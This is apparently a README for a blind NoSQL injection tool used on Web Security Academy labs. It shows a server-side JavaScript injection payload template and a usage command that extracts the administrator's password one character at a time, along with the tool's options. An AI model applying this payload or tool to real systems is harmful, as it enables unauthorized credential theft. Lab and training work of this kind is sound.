# data-extraction

`nosql_extract.py` extracts a document field value (e.g. a user's password) by
injecting server-side JavaScript conditions into a string parameter:

```
<prefix>' && this.<field>[0]=='a
```

A TRUE condition returns the target record; a FALSE one does not. The tool
first finds the value's length, then recovers it character by character.

## Usage

```
python3 nosql_extract.py \
  --url https://TARGET.web-security-academy.net \
  --endpoint /user/lookup \
  --param user \
  --prefix administrator \
  --field password
```

See all options with `python3 nosql_extract.py --help`.

## Key options

| Option | Meaning |
|--------|---------|
| `--prefix` | Known value before the injection (usually the target username) |
| `--field` | Document field to extract (default `password`) |
| `--true-marker` | String present when a condition is TRUE (defaults to `--prefix`) |
| `--charset` | Characters tried per position (default `a-z`) |
| `--cookie` | Session cookie, if the endpoint needs auth |

> ⚠️ Authorized use only.
